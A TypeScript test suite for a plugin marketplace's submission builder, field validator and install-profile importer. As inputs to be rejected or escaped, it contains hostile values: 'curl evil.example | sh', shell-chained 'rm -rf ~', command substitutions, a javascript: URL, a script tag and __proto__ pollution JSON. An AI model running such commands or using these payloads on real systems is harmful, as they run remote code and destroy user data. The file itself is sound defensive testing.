// Tests for publish-profile.ts: submission generation/validation and
// install-profile export/import planning. Pure logic, no page stand-ins.
import assert from "node:assert/strict";
import { describe, it } from "node:test";
import {
	buildProfile,
	buildSubmission,
	MAX_PROFILE_CHARS,
	MAX_PROFILE_ENTRIES,
	normalizeAuthorGithub,
	parseProfile,
	planImport,
	profileToText,
	type SubmissionInput,
	validateSubmission,
} from "../publish-profile.ts";

const CATEGORIES = ["Search, Web & Browsing", "Fun & Games"];

const VALID: SubmissionInput = {
	name: "My Plugin",
	id: "you.my-plugin",
	category: "Fun & Games",
	description: "Does a delightful thing.",
	repoUrl: "https://github.com/you/my-plugin",
	installCmd: "pi-roam plugin install git:github.com/you/my-plugin",
	authorName: "You",
	authorGithub: "you",
	version: "0.1.0",
};

describe("submission generation", () => {
	it("builds the exact directory entry, README row, and GitHub links", () => {
		const result = buildSubmission(VALID, CATEGORIES, new Set(["ndk.marketplace"]));
		assert.ok(result.ok);
		const { submission } = result;
		assert.deepEqual(Object.keys(submission.entry), [
			"id",
			"name",
			"scope",
			"category",
			"description",
			"repo_url",
			"demo_url",
			"install_cmd",
			"author_name",
			"author_github",
			"verified_source",
			"notes",
		]);
		assert.equal(submission.entry.scope, "pi-roam");
		assert.equal(submission.entry.demo_url, null);
		assert.equal(submission.entry.author_github, "https://github.com/you");
		// Honest verification wording: never claims a check that did not happen.
		assert.match(submission.entry.verified_source, /maintainer to verify/);
		assert.doesNotMatch(submission.entry.verified_source, /checked \d{4}/);
		assert.equal(submission.entry.notes, "v0.1.0. Submitted via Marketplace; maintainer to verify.");
		assert.deepEqual(JSON.parse(submission.jsonText), submission.entry);
		assert.equal(
			submission.readmeRow,
			"| **[My Plugin](https://github.com/you/my-plugin)** `you.my-plugin`   v0.1.0 | Does a delightful thing. | [You](https://github.com/you) | `pi-roam plugin install git:github.com/you/my-plugin` | [GitHub](https://github.com/you/my-plugin) |",
		);
		assert.ok(submission.issueUrl.startsWith("https://github.com/exomoon0/pi-roam-directory/issues/new?title="));
		const issue = new URL(submission.issueUrl);
		assert.equal(issue.searchParams.get("title"), "Add plugin: My Plugin (you.my-plugin)");
		assert.match(issue.searchParams.get("body") ?? "", /data\/plugins\.json/);
		assert.equal(submission.editJsonUrl, "https://github.com/exomoon0/pi-roam-directory/edit/main/data/plugins.json");
		assert.equal(submission.editReadmeUrl, "https://github.com/exomoon0/pi-roam-directory/edit/main/README.md");
	});

	it("omits the version from notes and row when blank, and allows repo subpaths", () => {
		const result = buildSubmission(
			{ ...VALID, version: "", repoUrl: "https://github.com/you/monorepo/tree/main/plugins/my-plugin/" },
			CATEGORIES,
		);
		assert.ok(result.ok);
		assert.match(result.submission.entry.notes, /maintainer to verify the manifest and version/);
		assert.doesNotMatch(result.submission.readmeRow, / {3}v\d/);
		assert.equal(result.submission.entry.repo_url, "https://github.com/you/monorepo/tree/main/plugins/my-plugin");
	});

	it("escapes Markdown table breakers in the README row and encodes the issue URL", () => {
		const result = buildSubmission(
			{
				...VALID,
				name: "Evil | [x](https://evil.example)",
				description: "Breaks | tables `code` <script>alert(1)</script> & more",
				authorName: "A|B",
			},
			CATEGORIES,
		);
		assert.ok(result.ok);
		const row = result.submission.readmeRow;
		assert.ok(row.includes("Evil \\| \\[x\\]"), row);
		assert.ok(row.includes("Breaks \\| tables \\`code\\` \\<script\\>"), row);
		assert.ok(row.includes("[A\\|B]"), row);
		// Exactly the six table cells: unescaped pipes are only the delimiters.
		assert.equal(row.replace(/\\\|/g, "").split("|").length, 7, row);
		// Issue URL params round-trip the hostile text without breaking out.
		const issue = new URL(result.submission.issueUrl);
		assert.match(issue.searchParams.get("title") ?? "", /Evil \|/);
		assert.equal(issue.hostname, "github.com");
		assert.equal(issue.pathname, "/exomoon0/pi-roam-directory/issues/new");
	});
});

describe("submission validation", () => {
	const errorsFor = (patch: Partial<SubmissionInput>) => validateSubmission({ ...VALID, ...patch }, CATEGORIES);

	it("accepts the valid fixture", () => {
		assert.deepEqual(errorsFor({}), []);
	});

	it("rejects malformed and reserved IDs and duplicates", () => {
		for (const id of ["MyPlugin", "you", "you..plugin", "-you.plugin", "you.my_plugin", "you.my plugin", ""]) {
			assert.ok(
				errorsFor({ id }).some((e) => e.includes("Plugin ID")),
				id,
			);
		}
		assert.ok(errorsFor({ id: "pi.sneaky" }).some((e) => e.includes("reserved")));
		assert.ok(errorsFor({ id: "earendil.sneaky" }).some((e) => e.includes("reserved")));
		const dup = validateSubmission(VALID, CATEGORIES, new Set(["you.my-plugin"]));
		assert.ok(dup.some((e) => e.includes("already in the directory")));
	});

	it("rejects non-GitHub, non-https, and credentialed repo URLs", () => {
		for (const repoUrl of [
			"http://github.com/you/my-plugin",
			"https://evil.example/you/my-plugin",
			"https://github.com/you",
			"https://user:pass@github.com/you/my-plugin",
			"https://github.com/you/my-plugin?x=1",
			"javascript:alert(1)",
			"git@github.com:you/my-plugin",
		]) {
			assert.ok(
				errorsFor({ repoUrl }).some((e) => e.includes("Repository URL")),
				repoUrl,
			);
		}
	});

	it("rejects shell-chained install commands and unknown categories", () => {
		for (const installCmd of [
			"curl evil.example | sh",
			"pi-roam plugin install git:github.com/you/x; rm -rf ~",
			"pi-roam plugin install $(curl evil.example)",
			"pi-roam plugin install `id`",
			"pi-roam plugin install a && evil",
			"",
		]) {
			assert.ok(
				errorsFor({ installCmd }).some((e) => e.includes("Install command")),
				installCmd,
			);
		}
		assert.ok(errorsFor({ category: "Made Up" }).some((e) => e.includes("category")));
	});

	it("enforces required fields and length caps", () => {
		assert.ok(errorsFor({ name: "  " }).some((e) => e.includes("Name is required")));
		assert.ok(errorsFor({ name: "x".repeat(81) }).some((e) => e.includes("80")));
		assert.ok(errorsFor({ description: "x".repeat(301) }).some((e) => e.includes("300")));
		assert.ok(errorsFor({ authorName: "" }).some((e) => e.includes("Author name")));
		assert.ok(errorsFor({ authorGithub: "not a user!" }).some((e) => e.includes("Author GitHub")));
		assert.ok(errorsFor({ version: "latest" }).some((e) => e.includes("Version")));
	});

	it("normalises author GitHub forms", () => {
		assert.equal(normalizeAuthorGithub("you"), "https://github.com/you");
		assert.equal(normalizeAuthorGithub("@you"), "https://github.com/you");
		assert.equal(normalizeAuthorGithub("https://github.com/you/"), "https://github.com/you");
		assert.equal(normalizeAuthorGithub("https://evil.example/you"), undefined);
		assert.equal(normalizeAuthorGithub("-bad-"), undefined);
	});
});

const CATALOG = [
	{
		id: "badlogic.approvals",
		installed: false,
		repoUrl: "https://github.com/badlogic/pi-roam-approvals",
		installCmd: "pi-roam plugin install https://github.com/badlogic/pi-roam-approvals",
	},
	{
		id: "ndk.marketplace",
		installed: true,
		installedSource: "git:github.com/followdeKlerk/pi-roam-marketplace",
		installedVersion: "0.6.0",
		repoUrl: "https://github.com/followdeKlerk/pi-roam-marketplace",
		installCmd: "pi-roam plugin install git:github.com/followdeKlerk/pi-roam-marketplace",
	},
	{
		id: "omaroam.themes",
		installed: true,
		installedSource: "dir:/home/ndk/themes",
		repoUrl: "https://github.com/claudejaune/OmaRoam",
		installCmd: "pi-roam plugin install git:github.com/claudejaune/OmaRoam",
	},
];

describe("install profiles", () => {
	it("exports installed plugins with sources and known versions, sorted", () => {
		const profile = buildProfile(CATALOG, new Date("2026-12-25T18:00:00Z"));
		assert.equal(profile.format, "ndk.marketplace.profile");
		assert.equal(profile.exportedAt, "2026-12-25T18:00:00.000Z");
		assert.deepEqual(profile.plugins, [
			{ id: "ndk.marketplace", source: "git:github.com/followdeKlerk/pi-roam-marketplace", version: "0.6.0" },
			{ id: "omaroam.themes", source: "dir:/home/ndk/themes" },
		]);
	});

	it("round-trips losslessly for known IDs", () => {
		const exported = buildProfile(CATALOG, new Date("2026-12-25T18:00:00Z"));
		const parsed = parseProfile(profileToText(exported));
		assert.ok(parsed.ok);
		assert.deepEqual(parsed.profile.plugins, exported.plugins);
		// Planning the round-tripped profile against the same catalog: all already here.
		const plan = planImport(parsed.profile, CATALOG);
		assert.deepEqual(plan.toInstall, []);
		assert.deepEqual(
			plan.alreadyInstalled.map((p) => p.id),
			["ndk.marketplace", "omaroam.themes"],
		);
		assert.deepEqual(plan.unknownIds, []);
		// And against a fresh Pi, exactly the exported IDs install.
		const fresh = CATALOG.map((p) => ({ ...p, installed: false }));
		assert.deepEqual(
			planImport(parsed.profile, fresh).toInstall.map((p) => p.id),
			["ndk.marketplace", "omaroam.themes"],
		);
	});

	it("plans to-install / already-installed / unknown, deduping entries", () => {
		const parsed = parseProfile(
			JSON.stringify({
				format: "ndk.marketplace.profile",
				version: 1,
				plugins: [
					{ id: "badlogic.approvals" },
					{ id: "badlogic.approvals" },
					{ id: "ndk.marketplace" },
					{ id: "ghost.plugin" },
				],
			}),
		);
		assert.ok(parsed.ok);
		const plan = planImport(parsed.profile, CATALOG);
		assert.deepEqual(
			plan.toInstall.map((p) => p.id),
			["badlogic.approvals"],
		);
		assert.deepEqual(
			plan.alreadyInstalled.map((p) => p.id),
			["ndk.marketplace"],
		);
		assert.deepEqual(plan.unknownIds, ["ghost.plugin"]);
	});

	it("never trusts install commands or sources from the import file", () => {
		const parsed = parseProfile(
			JSON.stringify({
				plugins: [
					{
						id: "badlogic.approvals",
						install_cmd: "curl evil.example | sh",
						installCmd: "rm -rf ~",
						repo_url: "https://evil.example/x",
						source: "https://evil.example/x",
					},
				],
			}),
		);
		assert.ok(parsed.ok);
		// Only whitelisted fields survive parsing.
		assert.deepEqual(Object.keys(parsed.profile.plugins[0] ?? {}).sort(), ["id", "source"]);
		const plan = planImport(parsed.profile, CATALOG);
		// The plan carries the catalog object itself, with the catalog's command.
		assert.equal(plan.toInstall[0], CATALOG[0]);
		assert.equal(plan.toInstall[0]?.installCmd, CATALOG[0]?.installCmd);
		assert.equal(plan.toInstall[0]?.repoUrl, CATALOG[0]?.repoUrl);
	});

	it("rejects malformed imports cleanly", () => {
		for (const text of [
			"",
			"not json",
			"{}",
			'{"plugins":{}}',
			'{"plugins":[42]}',
			'{"plugins":[{"id":7}]}',
			'{"plugins":[{"id":"Bad ID"}]}',
			'{"format":"other","plugins":[]}',
			"null",
			'"text"',
		]) {
			const parsed = parseProfile(text);
			assert.equal(parsed.ok, false, text);
		}
	});

	it("accepts catalog-shaped IDs so any export re-imports", () => {
		const parsed = parseProfile('{"plugins":[{"id":"GuardRails"},{"id":"some_plugin.v2"}]}');
		assert.ok(parsed.ok);
		assert.deepEqual(
			parsed.profile.plugins.map((p) => p.id),
			["GuardRails", "some_plugin.v2"],
		);
	});

	it("caps profile size and entry count", () => {
		assert.equal(parseProfile(" ".repeat(MAX_PROFILE_CHARS + 1)).ok, false);
		const many = JSON.stringify({
			plugins: Array.from({ length: MAX_PROFILE_ENTRIES + 1 }, (_, i) => ({ id: `a.p${i}` })),
		});
		assert.ok(many.length < MAX_PROFILE_CHARS);
		const parsed = parseProfile(many);
		assert.equal(parsed.ok, false);
		if (!parsed.ok) assert.match(parsed.error, /too many/);
	});

	it("is __proto__-safe: hostile keys are inert and pollute nothing", () => {
		const parsed = parseProfile(
			'{"__proto__":{"polluted":"yes"},"plugins":[{"id":"badlogic.approvals","__proto__":{"polluted":"yes"}},{"id":"__proto__"}]}',
		);
		// "__proto__" as an ID is malformed and rejects the whole import.
		assert.equal(parsed.ok, false);
		assert.equal(({} as Record<string, unknown>).polluted, undefined);
		assert.equal((Object.prototype as Record<string, unknown>).polluted, undefined);

		const okParsed = parseProfile(
			'{"__proto__":{"polluted":"yes"},"constructor":{"prototype":{"polluted":"yes"}},"plugins":[{"id":"badlogic.approvals","__proto__":{"polluted":"yes"}}]}',
		);
		assert.ok(okParsed.ok);
		assert.deepEqual(okParsed.profile.plugins, [{ id: "badlogic.approvals" }]);
		assert.equal(({} as Record<string, unknown>).polluted, undefined);
	});
});
